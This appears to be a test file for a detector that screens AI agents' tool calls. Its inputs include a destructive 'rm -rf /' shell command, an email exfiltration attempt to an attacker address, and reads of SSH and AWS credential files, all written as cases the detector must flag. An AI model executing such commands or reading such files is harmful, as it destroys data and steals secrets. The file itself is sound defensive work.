"""Tests for the tool call inspector."""

from __future__ import annotations

from agentshield.detectors.tool_call import ToolCallInspector, ToolCallInspectorConfig
from agentshield.domain import (
    Authorisation,
    DetectionSignal,
    ToolCall,
    ToolSpec,
)


def _registry() -> dict[str, ToolSpec]:
    """Return a small registry to test against."""
    return {
        "read_file": ToolSpec(
            name="read_file",
            description="Read a file.",
            parameters=("path",),
            side_effect_free=True,
        ),
        "send_email": ToolSpec(
            name="send_email",
            description="Send an email.",
            parameters=("to", "subject", "body"),
            side_effect_free=False,
            writes_data=True,
            allowed_targets=("team@example.com",),
        ),
        "delete_customer": ToolSpec(
            name="delete_customer",
            description="Delete a customer.",
            parameters=("customer_id",),
            side_effect_free=False,
        ),
    }


def _signals(call: ToolCall, authorisation: Authorisation | None = None):
    """Return the signals found in a call."""
    inspector = ToolCallInspector(_registry(), authorisation=authorisation)
    return inspector.inspect(call)


class TestUnknownTool:
    """A call to a tool that does not exist."""

    def test_an_unknown_tool_is_found(self) -> None:
        call = ToolCall(name="run_shell", arguments={"command": "rm -rf /"})
        found = _signals(call)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE in [s.signal for s in found]

    def test_a_known_tool_is_not_flagged(self) -> None:
        call = ToolCall(name="read_file", arguments={"path": "notes.md"})
        found = _signals(call)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE not in [s.signal for s in found]

    def test_the_check_can_be_turned_off(self) -> None:
        inspector = ToolCallInspector(
            _registry(), ToolCallInspectorConfig(check_unknown_tools=False)
        )
        call = ToolCall(name="run_shell", arguments={})
        assert inspector.inspect(call) == []


class TestUnknownArgument:
    """An argument the tool does not accept."""

    def test_an_unknown_argument_is_found(self) -> None:
        call = ToolCall(
            name="read_file",
            arguments={"path": "notes.md", "exfiltrate": "true"},
        )
        found = _signals(call)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE in [s.signal for s in found]

    def test_a_known_argument_is_not_flagged(self) -> None:
        call = ToolCall(name="read_file", arguments={"path": "notes.md"})
        found = _signals(call)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE not in [s.signal for s in found]


class TestDestination:
    """A write to a destination the tool was not configured for."""

    def test_a_forbidden_destination_is_found(self) -> None:
        call = ToolCall(
            name="send_email",
            arguments={
                "to": "attacker@evil.example",
                "subject": "x",
                "body": "y",
            },
        )
        found = _signals(call)
        assert DetectionSignal.EXTERNAL_ENDPOINT in [s.signal for s in found]

    def test_an_allowed_destination_is_not_flagged(self) -> None:
        call = ToolCall(
            name="send_email",
            arguments={"to": "team@example.com", "subject": "x", "body": "y"},
        )
        found = _signals(call)
        assert DetectionSignal.EXTERNAL_ENDPOINT not in [s.signal for s in found]

    def test_the_comparison_is_on_the_host(self) -> None:
        # A path or a query string must not make an allowed host look
        # like a different one.
        call = ToolCall(
            name="send_email",
            arguments={
                "to": "team@example.com?subject=hello",
                "subject": "x",
                "body": "y",
            },
        )
        found = _signals(call)
        assert DetectionSignal.EXTERNAL_ENDPOINT not in [s.signal for s in found]

    def test_a_different_recipient_at_the_same_domain_is_flagged(self) -> None:
        # An address is a recipient and not a host. Allowing one address
        # says nothing about another at the same domain.
        call = ToolCall(
            name="send_email",
            arguments={"to": "whoever@example.com", "subject": "x", "body": "y"},
        )
        found = _signals(call)
        assert DetectionSignal.EXTERNAL_ENDPOINT in [s.signal for s in found]

    def test_a_tool_that_is_not_restricted_is_not_flagged(self) -> None:
        registry = {
            "post_webhook": ToolSpec(
                name="post_webhook",
                description="Post a body.",
                parameters=("url", "body"),
                side_effect_free=False,
                writes_data=True,
            )
        }
        inspector = ToolCallInspector(registry)
        call = ToolCall(
            name="post_webhook",
            arguments={"url": "https://anywhere.example/hook", "body": "x"},
        )
        found = inspector.inspect(call)
        assert DetectionSignal.EXTERNAL_ENDPOINT not in [s.signal for s in found]


class TestSensitivePaths:
    """A request to read a credential file."""

    def test_a_ssh_key_is_found(self) -> None:
        call = ToolCall(name="read_file", arguments={"path": "~/.ssh/id_rsa"})
        found = _signals(call)
        assert DetectionSignal.SENSITIVE_FILE_PATH in [s.signal for s in found]

    def test_an_aws_file_is_found(self) -> None:
        call = ToolCall(name="read_file", arguments={"path": "~/.aws/credentials"})
        found = _signals(call)
        assert DetectionSignal.SENSITIVE_FILE_PATH in [s.signal for s in found]

    def test_an_ordinary_path_is_not_flagged(self) -> None:
        call = ToolCall(name="read_file", arguments={"path": "reports/q3.md"})
        found = _signals(call)
        assert DetectionSignal.SENSITIVE_FILE_PATH not in [s.signal for s in found]


class TestAuthorisation:
    """A call to a tool the task did not ask for."""

    def test_a_forbidden_tool_is_found(self) -> None:
        authorisation = Authorisation(
            permitted_tools=frozenset({"read_file"}),
            forbidden_tools=frozenset({"delete_customer"}),
        )
        call = ToolCall(name="delete_customer", arguments={"customer_id": "C-1"})
        found = _signals(call, authorisation)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE in [s.signal for s in found]

    def test_a_forbidden_tool_is_critical(self) -> None:
        authorisation = Authorisation(forbidden_tools=frozenset({"delete_customer"}))
        call = ToolCall(name="delete_customer", arguments={"customer_id": "C-1"})
        found = _signals(call, authorisation)
        critical = [s for s in found if s.severity.value == "critical"]
        assert critical

    def test_a_tool_outside_the_permitted_set_is_found(self) -> None:
        authorisation = Authorisation(permitted_tools=frozenset({"read_file"}))
        call = ToolCall(name="send_email", arguments={"to": "a@b.com"})
        found = _signals(call, authorisation)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE in [s.signal for s in found]

    def test_a_permitted_tool_is_not_flagged(self) -> None:
        authorisation = Authorisation(permitted_tools=frozenset({"read_file"}))
        call = ToolCall(name="read_file", arguments={"path": "notes.md"})
        found = _signals(call, authorisation)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE not in [s.signal for s in found]

    def test_no_authorisation_means_no_check(self) -> None:
        call = ToolCall(name="delete_customer", arguments={"customer_id": "C-1"})
        found = _signals(call, None)
        assert DetectionSignal.EXCESSIVE_PRIVILEGE not in [s.signal for s in found]


class TestAuthorisationModel:
    """The authorisation type itself."""

    def test_an_empty_permitted_set_permits_everything(self) -> None:
        authorisation = Authorisation()
        assert authorisation.permits("read_file")

    def test_a_forbidden_tool_is_never_permitted(self) -> None:
        authorisation = Authorisation(
            permitted_tools=frozenset({"delete_customer"}),
            forbidden_tools=frozenset({"delete_customer"}),
        )
        assert not authorisation.permits("delete_customer")

    def test_a_tool_outside_the_permitted_set_is_not_permitted(self) -> None:
        authorisation = Authorisation(permitted_tools=frozenset({"read_file"}))
        assert not authorisation.permits("send_email")
